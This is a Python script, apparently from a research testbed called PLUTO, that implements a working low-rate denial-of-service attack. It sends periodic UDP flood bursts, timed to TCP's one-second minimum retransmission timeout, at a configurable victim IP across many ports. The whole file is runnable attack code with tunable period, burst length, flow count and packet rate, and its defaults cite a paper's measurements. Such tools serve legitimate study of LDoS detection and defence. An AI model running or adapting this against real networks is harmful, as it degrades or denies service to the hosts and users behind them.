#!/usr/bin/env python3
"""
PLUTO Standard LDoS Attacker Script
===================================
Generates standard Low-Rate DoS (LDoS) attack bursts with fixed period (T) and
burst duration (L). Exploit TCP RTO vulnerability by flooding UDP bursts periodically.

Usage:
    python attacker_traffic.py --target 10.0.0.1 --duration 60 --t 1.0 --l 0.212 --flows 72
"""

import argparse
import os
import random
import socket
import sys
import time

VICTIM_IP = "10.0.0.1"
PKT_SZ    = 1400


def run_fixed_attack(target, flows, duration, t_period=1.0, l_duration=0.212,
                      pkt_rate=None, log_path="/tmp/attacker_fixed.log"):
    """Core fixed-rate LDoS burst generator — importable by traffic_generator.py.

    pkt_rate: target packets-per-second during each burst. None = full line rate
              (original behaviour: send 50 pkts per loop iteration as fast as possible).
    """
    out_file = None
    if log_path:
        log_dir = os.path.dirname(log_path)
        if log_dir and not os.path.exists(log_dir):
            os.makedirs(log_dir, exist_ok=True)
        try:
            if os.path.exists(log_path):
                os.remove(log_path)
        except OSError:
            pass
        out_file = open(log_path, "w", buffering=1)

    def log_print(msg):
        print(msg)
        sys.stdout.flush()
        if out_file:
            out_file.write(msg + "\n")
            out_file.flush()

    ports = list(range(9000, 9000 + flows))
    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    payload = b"\x00" * PKT_SZ
    port_pool = [random.choice(ports) for _ in range(500)]

    log_print(f"[ATTACKER-FIXED] Standard LDoS Attack -> {target}")
    rate_label = f"{pkt_rate} pps" if pkt_rate is not None else "max (line rate)"
    log_print(f"[ATTACKER-FIXED] Parameters : T={t_period}s | L={l_duration}s | Flows={flows} | Duration={duration}s | Rate={rate_label}")
    log_print(f"[ATTACKER-FIXED] Log File   : {log_path}\n")

    burst_n = 0
    start_time = time.time()

    try:
        while True:
            if duration > 0 and (time.time() - start_time) >= duration:
                log_print(f"[ATTACKER-FIXED] Reached duration limit ({duration}s). Stopping attack.")
                break

            t0 = time.time()
            cnt = 0
            idx = 0
            pool_len = len(port_pool)
            batch = 50
            batch_sleep = (batch / pkt_rate) if pkt_rate is not None else 0.0
            while (time.time() - t0) < l_duration:
                try:
                    for _ in range(batch):
                        sock.sendto(payload, (target, port_pool[idx]))
                        idx = (idx + 1) % pool_len
                    cnt += batch
                    if batch_sleep > 0:
                        time.sleep(batch_sleep)
                except Exception:
                    pass

            burst_n += 1
            dur = time.time() - t0
            log_print(f"[ATTACKER-FIXED] Burst #{burst_n:2d}: Sent {cnt:5d} UDP flood pkts in {dur:.3f}s (T={t_period}s, L={l_duration}s)")

            gap = t_period - dur
            if gap > 0:
                time.sleep(gap)
    except KeyboardInterrupt:
        log_print("\n[ATTACKER-FIXED] Interrupted by user.")
    finally:
        sock.close()
        log_print("[ATTACKER-FIXED] Attack terminated.")
        if out_file:
            out_file.close()


def main():
    parser = argparse.ArgumentParser(description="PLUTO Standard LDoS Attacker Script")
    parser.add_argument("--target",   default=VICTIM_IP, help="Victim target IP (default: 10.0.0.1)")
    parser.add_argument("--t",        type=float, default=1.0, help="Fixed attack period T in seconds (default: 1.0s = minRTO, RFC 2988)")
    parser.add_argument("--l",        type=float, default=0.212, help="Fixed burst duration L in seconds (default: 0.212s, paper's measured avg RTT)")
    parser.add_argument("--flows",    type=int, default=72, help="Number of attacker UDP ports/flows (default: 72, paper's IP pool size)")
    parser.add_argument("--duration", type=int, default=60, help="Total attack duration in seconds (default: 60s)")
    parser.add_argument("--rate",     type=float, default=None, help="Target packet rate in packets/sec during each burst (default: None = full line rate)")
    parser.add_argument("--log",      default="/tmp/attacker_fixed.log", help="Log file path (default: /tmp/attacker_fixed.log)")
    args = parser.parse_args()

    run_fixed_attack(
        target=args.target, flows=args.flows, duration=args.duration,
        t_period=args.t, l_duration=args.l, pkt_rate=args.rate, log_path=args.log,
    )


if __name__ == "__main__":
    main()